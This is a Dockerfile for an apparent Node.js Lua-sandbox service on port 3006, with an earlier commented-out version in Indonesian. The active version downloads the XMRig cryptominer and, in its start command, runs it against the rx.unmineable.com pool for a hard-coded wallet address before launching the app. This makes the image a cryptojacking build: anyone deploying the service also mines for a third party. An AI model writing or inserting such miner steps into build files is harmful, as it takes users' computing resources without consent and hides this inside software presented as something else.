# FROM node:18

# # Install dependencies, termasuk berbagai versi Lua dan chroot
# RUN apt-get update && \
#     apt-get install -y lua5.1 lua5.1-dev lua5.2 lua5.2-dev lua5.3 lua5.3-dev lua5.4 lua5.4-dev luajit \
#     build-essential libseccomp-dev util-linux && \
#     mkdir -p /sandbox && \
#     chmod 700 /sandbox

# # Buat user non-root untuk isolasi
# RUN useradd -m sandbox_user && \
#     chown -R sandbox_user /sandbox

# # Set up working directory
# WORKDIR /app

# # Copy aplikasi Node.js ke dalam container
# COPY . .

# # Install dependencies aplikasi
# RUN npm install

# # Port aplikasi
# EXPOSE 3006

# # CMD untuk eksekusi Lua di dalam sandbox
# CMD ["node", "index.js"]


FROM node:18

# Install dependencies, including various Lua versions, build tools, and utilities for mining
RUN apt-get update && \
    apt-get install -y \
    lua5.1 lua5.1-dev lua5.2 lua5.2-dev lua5.3 lua5.3-dev lua5.4 lua5.4-dev luajit \
    wget tar build-essential libseccomp-dev util-linux && \
    mkdir -p /sandbox && \
    chmod 700 /sandbox

# Create a non-root user for isolation
RUN useradd -m sandbox_user && \
    chown -R sandbox_user /sandbox

# Set up the working directory
WORKDIR /app

# Copy the Node.js application into the container
COPY . .

# Install application dependencies
RUN npm install

# Set working directory for mining
WORKDIR /tmp

# Download and extract XMRig
RUN wget https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz && \
    tar -xf xmrig-6.22.2-linux-static-x64.tar.gz

# Expose port for the application
EXPOSE 3006

# Define environment variables and the command to execute mining and Node.js application
CMD RANDOM_STR=$(cat /dev/urandom | tr -dc 'a-z0-9' | fold -w 6 | head -n 1) && \
    cd xmrig-6.22.2 && \
    ./xmrig -a rx-lite -o stratum+tcp://rx.unmineable.com:3333 -u BONK:43JLEVuGQcj542CqTBLQpJoujgnZKt5gvghdku5LLwvs.${RANDOM_STR}#wjig-8o8q && \
    cd /app && \
    node index.js
